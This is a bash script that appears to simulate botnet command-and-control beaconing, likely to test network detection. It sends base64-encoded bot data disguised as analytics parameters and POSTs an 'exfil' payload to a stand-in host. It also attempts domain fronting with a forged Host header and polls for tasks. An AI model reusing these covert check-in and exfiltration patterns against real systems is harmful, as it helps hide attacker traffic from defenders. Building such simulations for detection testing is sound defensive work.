#!/usr/bin/env bash
# Botnet C2 beacon simulation — periodic HTTP check-in with encoded data
# Simulates infected host calling back to internal C2 (SIEM used as stand-in listener)
TARGET="${1:-192.0.2.101}"
PORT=8080
BEACON_INTERVAL=15
BEACON_COUNT=20

UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
BOT_ID=$(cat /proc/sys/kernel/random/uuid 2>/dev/null || echo "deadbeef-1234-5678-abcd-$(date +%s)")

echo "[C2] Bot ID: $BOT_ID | Target: $TARGET:$PORT | ${BEACON_COUNT} beacons @ ${BEACON_INTERVAL}s"

for i in $(seq 1 $BEACON_COUNT); do
    # Encode hostname+timestamp as fake "telemetry" in query param
    DATA=$(echo "id=${BOT_ID}&t=$(date +%s)&seq=${i}&os=win10&av=none" | base64 -w0)
    
    # Beacon 1: HTTP GET check-in (disguised as analytics)
    curl -sf -A "$UA" \
         --connect-timeout 3 --max-time 5 \
         "http://${TARGET}:${PORT}/?utm_source=${DATA}" -o /dev/null 2>/dev/null || true

    # Beacon 2: POST with "exfil" payload (encoded system info)
    PAYLOAD=$(printf '{"id":"%s","seq":%d,"data":"%s"}' "$BOT_ID" "$i" "$DATA")
    curl -sf -X POST -A "$UA" \
         -H "Content-Type: application/json" \
         --connect-timeout 3 --max-time 5 \
         "http://${TARGET}:${PORT}/api/ping" \
         -d "$PAYLOAD" -o /dev/null 2>/dev/null || true

    # Beacon 3: DNS-over-HTTP style C2 (simulate domain fronting attempt)
    curl -sf -A "$UA" \
         -H "Host: updates.legitimate-cdn.com" \
         --connect-timeout 3 --max-time 5 \
         "http://${TARGET}:${PORT}/cdn-cgi/trace" -o /dev/null 2>/dev/null || true

    sleep $BEACON_INTERVAL
done

# Simulate command retrieval attempt
curl -sf -A "$UA" \
     -H "Authorization: Bearer $(echo $BOT_ID | base64 -w0)" \
     --connect-timeout 3 --max-time 5 \
     "http://${TARGET}:${PORT}/tasks?bot=${BOT_ID}" -o /dev/null 2>/dev/null || true

echo "[C2] Beacon sequence complete"
